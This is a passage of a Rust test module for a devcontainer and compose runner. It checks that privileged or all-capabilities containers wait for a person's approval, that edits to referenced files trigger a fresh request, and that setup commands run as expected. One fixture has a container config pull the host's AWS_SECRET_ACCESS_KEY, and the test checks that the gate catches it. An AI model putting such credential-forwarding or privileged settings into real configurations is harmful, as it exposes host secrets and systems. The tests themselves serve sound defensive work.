        assert_eq!((out["services"]["db"]["privileged"].clone(), out["services"]["db"]["volumes"].as_array().unwrap().len()), (json!(true), 2));
        assert_eq!(out["services"]["app"]["entrypoint"], json!(["sh", "-c", KEEPALIVE]));
        assert!(!out.to_string().contains("\"/forge\""));
        let no_main = Plan { source: Source::Compose { files: vec![], service: "web".into(), run_services: vec![] }, ..p };
        assert!(vet_compose(&rendered, &no_main, "shop", &cx, false).unwrap_err().contains("no service web"));
        let _ = std::fs::remove_dir_all(repo);
    }

    #[test]
    fn the_grant_hash_covers_what_the_file_points_at() {
        let (repo, cx) = dc_repo("hash", Path::new(DATA));
        let cfg = json!({"build": {"dockerfile": "Dockerfile"}, "initializeCommand": "bash scripts/init.sh --x", "dockerComposeFile": "compose.yml"});
        let text = cfg.to_string();
        std::fs::write(repo.join(".devcontainer/Dockerfile"), "FROM x").unwrap();
        std::fs::create_dir_all(repo.join("scripts")).unwrap();
        std::fs::write(repo.join("scripts/init.sh"), "echo a").unwrap();
        std::fs::write(repo.join(".devcontainer/compose.yml"), "services: {}").unwrap();
        let h0 = grant_hash(&cx, &text, &cfg);
        assert_eq!(h0, grant_hash(&cx, &text, &cfg));
        for (f, body) in [(".devcontainer/Dockerfile", "FROM y"), ("scripts/init.sh", "echo b"), (".devcontainer/compose.yml", "services: {a: {}}")] {
            let path = repo.join(f);
            let old = std::fs::read_to_string(&path).unwrap();
            std::fs::write(&path, body).unwrap();
            assert_ne!(h0, grant_hash(&cx, &text, &cfg), "{f}");
            std::fs::write(&path, old).unwrap();
        }
        assert_ne!(h0, grant_hash(&cx, &format!("{text} "), &cfg));
        let _ = std::fs::remove_dir_all(repo);
    }

    #[test]
    fn the_start_asks_and_a_changed_file_asks_again() {
        let (e, tmp, pid) = super::super::tests::engine();
        let dc = tmp.join("toolbox").join(".devcontainer");
        std::fs::create_dir_all(&dc).unwrap();
        let file = dc.join("devcontainer.json");
        std::fs::write(&file, "{\"image\": \"x\", \"privileged\": true}").unwrap();
        let p = e.project(&pid).unwrap();
        let err = prepare(&e, &p, "docker").err().unwrap();
        assert!(err.contains("asks for more than a plain container") && err.contains("privileged"), "{err}");
        let open = crate::approvals::list(&e);
        let card = &open.as_array().unwrap()[0];
        assert_eq!(card["kind"], "devcontainer");
        assert_eq!(card["hereOnly"], true);
        // Allowed in the window: this file starts; an edit asks again.
        crate::authority::with_caller(crate::authority::Caller::Window, || crate::approvals::answer(&e, card["id"].as_str().unwrap(), true, card["digest"].as_str().unwrap())).unwrap();
        let _ = crate::approvals::wait(&e, card["id"].as_str().unwrap(), Duration::from_secs(5));
        let prep = prepare(&e, &p, "docker").ok().unwrap();
        assert_eq!(prep.plan.run_args, ["--privileged"]);
        std::fs::write(&file, "{\"image\": \"x\", \"privileged\": true, \"capAdd\": [\"ALL\"]}").unwrap();
        assert!(prepare(&e, &p, "docker").err().unwrap().contains("asks for more"));
        // A plain file needs nothing.
        std::fs::write(&file, "{\"image\": \"x\"}").unwrap();
        assert!(prepare(&e, &p, "docker").ok().unwrap().plan.run_args.is_empty());
        // N3: the computer's environment is read only once the person allowed it, and names only reach the card.
        std::fs::write(&file, "{\"image\": \"x\", \"containerEnv\": {\"X\": \"${localEnv:AWS_SECRET_ACCESS_KEY}\", \"H\": \"${localEnv:HOME}\"}}").unwrap();
        let err = prepare(&e, &p, "docker").err().unwrap();
        assert!(err.contains("AWS_SECRET_ACCESS_KEY") && !err.contains("HOME"), "{err}");
        let _ = std::fs::remove_dir_all(tmp);
    }

    /// Docker for real (`cargo test -- --ignored`): a tiny alpine devcontainer in a temp repo comes up, runs its
    /// postCreateCommand once and postStartCommand per start, runs a service through `docker exec`, and goes.
    #[test]
    #[ignore]
    fn docker_brings_a_devcontainer_up_runs_its_commands_and_removes_it() {
        let Some(bin) = containers::engine() else { return };
        if docker(&bin, &["info"], Duration::from_secs(30)).is_err() {
            return;
        }
        let (e, tmp, pid) = super::super::tests::engine();
        let _ = e.update_service(&pid, "app", &json!({"port": null}));
        let dc = tmp.join("toolbox").join(".devcontainer");
        std::fs::create_dir_all(&dc).unwrap();
        std::fs::write(
            dc.join("devcontainer.json"),
            r#"{
              // a comment
              "image": "alpine:3",
              "containerEnv": {"GREETING": "hello"},
              "remoteEnv": {"WHERE": "${containerWorkspaceFolder}", "P2": "${containerEnv:PATH}:/opt"},
              "postCreateCommand": "echo created >> /tmp/created && echo \"$GREETING\" > made-in-container.txt",
              "postStartCommand": ["sh", "-c", "echo started >> /tmp/started"],
              "features": {"ghcr.io/devcontainers/features/node:1": {}},
            }"#,
        )
        .unwrap();
        let p = e.project(&pid).unwrap();
        let name = dc_name(&pid);
        let _ = docker(&bin, &["rm", "-f", &name], Duration::from_secs(60));
        let info = up(&e, &p, "app").unwrap();
        let cat = |f: &str| docker(&bin, &["exec", &info.container_id, "cat", f], Duration::from_secs(30)).unwrap();
        assert_eq!(cat("/tmp/created"), "created\n");
        assert_eq!(cat("/tmp/started"), "started\n");
        // The workspace is the repo, mounted at /workspaces/<folder>.
        assert_eq!(std::fs::read_to_string(tmp.join("toolbox/made-in-container.txt")).unwrap(), "hello\n");
        assert_eq!(info.remote_workspace_folder, "/workspaces/toolbox");
        // A service: the exec line the supervisor runs, env by name.
        let s = e.store.services(Some(&pid)).remove(0);
        let s = Service { command: "echo \"svc $GREETING $SECRET_NAME $WHERE $P2\"".into(), cwd: ".".into(), ..s };
        let spec = Spec { project: pid.clone(), service: s.name.clone(), cmd: String::new(), cwd: tmp.clone(), env: [("SECRET_NAME".to_string(), "v4lue".to_string())].into(), port: None, restart_on_crash: false };
        let spec = wrap(&e, &p, &s, spec).unwrap();
        assert!(!spec.cmd.contains("v4lue"), "{}", spec.cmd);
        let (code, out) = run_capture(Command::new("sh").args(["-c", &spec.cmd]).envs(&spec.env), Duration::from_secs(60)).unwrap();
        assert_eq!(code, 0, "{out}");
        assert!(out.starts_with("svc hello v4lue /workspaces/toolbox /") && out.contains(":/usr/local/sbin:") && out.trim_end().ends_with(":/opt"), "{out}");
        // Reused while running; stopped and started again: postStart again, postCreate not.
        assert_eq!(up(&e, &p, "app").unwrap().container_id, info.container_id);
        on_stop(&e, &p, &s);
        assert_eq!(docker(&bin, &["container", "inspect", "-f", "{{.State.Running}}", &name], Duration::from_secs(15)).unwrap().trim(), "false");
        let again = up(&e, &p, "app").unwrap();
        assert_eq!(again.container_id, info.container_id);
        assert_eq!(cat("/tmp/created"), "created\n");
        assert_eq!(cat("/tmp/started"), "started\nstarted\n");
        assert!(e.logs.tail(&pid, Some("app"), 200).iter().any(|l| l.text.contains("feature ghcr.io/devcontainers/features/node:1")));
        remove(&e, &p);
        assert!(docker(&bin, &["container", "inspect", &name], Duration::from_secs(15)).is_err());
        let _ = std::fs::remove_dir_all(tmp);
    }
}
